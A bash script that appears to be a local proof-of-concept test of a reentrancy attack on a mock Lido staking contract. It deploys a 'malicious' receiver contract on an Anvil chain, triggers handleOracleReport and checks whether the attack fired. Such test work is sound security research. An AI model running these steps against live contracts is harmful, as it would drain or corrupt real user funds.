#!/bin/bash

set -e

# Change to project root
cd "$(dirname "$0")/../.."

RPC_URL="http://127.0.0.1:8545"
PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"
ADDRESS="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"

echo "=========================================="
echo "Complete Reentrancy Test"
echo "=========================================="
echo ""

# Check if Anvil is running
if ! pgrep -x "anvil" > /dev/null; then
    echo "Starting Anvil..."
    anvil > /tmp/anvil.log 2>&1 &
    sleep 3
fi

echo "Step 1: Deploy MockLido..."
MOCK_LIDO_OUTPUT=$(forge create contracts/MockLido.sol:MockLido \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY \
    --broadcast 2>&1)

MOCK_LIDO=$(echo "$MOCK_LIDO_OUTPUT" | grep "Deployed to:" | awk '{print $3}')
echo "MockLido: $MOCK_LIDO"
echo ""

echo "Step 2: Deploy MaliciousPostTokenRebaseReceiver..."
BYTECODE=$(forge inspect contracts/MaliciousPostTokenRebaseReceiver.sol:MaliciousPostTokenRebaseReceiver bytecode)
ARGS=$(cast abi-encode "constructor(address)" $MOCK_LIDO)
MALICIOUS_OUTPUT=$(cast send \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY \
    --create "${BYTECODE}${ARGS:2}" 2>&1)

MALICIOUS=$(echo "$MALICIOUS_OUTPUT" | grep "contractAddress" | awk '{print $2}')
echo "Malicious: $MALICIOUS"
echo ""

echo "Step 3: Set PostTokenRebaseReceiver..."
cast send $MOCK_LIDO \
    "setPostTokenRebaseReceiver(address)" \
    $MALICIOUS \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY \
    > /dev/null 2>&1
echo "Receiver set"
echo ""

echo "Step 4: Check Initial State..."
INITIAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
INITIAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)
echo "Initial Pooled Ether: $(cast --to-dec $INITIAL_POOLED)"
echo "Initial Shares: $(cast --to-dec $INITIAL_SHARES)"
echo ""

echo "Step 5: Trigger handleOracleReport (Reentrancy Attack)..."
TX_HASH=$(cast send $MOCK_LIDO \
    "handleOracleReport(uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256)" \
    $(date +%s) \
    86400 \
    1000 \
    9000000000000000000000 \
    0 \
    0 \
    0 \
    0 \
    7082000000000000000000000 \
    8633000000000000000000000 \
    --rpc-url $RPC_URL \
    --private-key $PRIVATE_KEY 2>&1 | grep "transactionHash" | awk '{print $2}' | tr -d '"' || echo "")

echo "Transaction Hash: $TX_HASH"
sleep 2
echo ""

echo "Step 6: Check Reentrancy Status..."
REENTRANCY_COUNT=$(cast call $MALICIOUS "reentrancyCount()" --rpc-url $RPC_URL)
ATTACKED=$(cast call $MALICIOUS "attacked()" --rpc-url $RPC_URL)
echo "Reentrancy Count: $(cast --to-dec $REENTRANCY_COUNT)"
echo "Attacked: $ATTACKED"
echo ""

echo "Step 7: Check Final State..."
FINAL_POOLED=$(cast call $MOCK_LIDO "getTotalPooledEther()" --rpc-url $RPC_URL)
FINAL_SHARES=$(cast call $MOCK_LIDO "getTotalShares()" --rpc-url $RPC_URL)
echo "Final Pooled Ether: $(cast --to-dec $FINAL_POOLED)"
echo "Final Shares: $(cast --to-dec $FINAL_SHARES)"
echo ""

echo "=========================================="
echo "Test Complete"
echo "=========================================="
echo ""
echo "Contract Addresses:"
echo "  MockLido: $MOCK_LIDO"
echo "  Malicious: $MALICIOUS"
echo ""
echo "Results:"
echo "  Reentrancy Count: $(cast --to-dec $REENTRANCY_COUNT)"
echo "  Attack Executed: $ATTACKED"
echo ""

# Save addresses for raw calls
cat > /tmp/reentrancy_addresses.env << EOF
MOCK_LIDO=$MOCK_LIDO
MALICIOUS=$MALICIOUS
RPC_URL=$RPC_URL
EOF

echo "Addresses saved to: /tmp/reentrancy_addresses.env"
echo ""

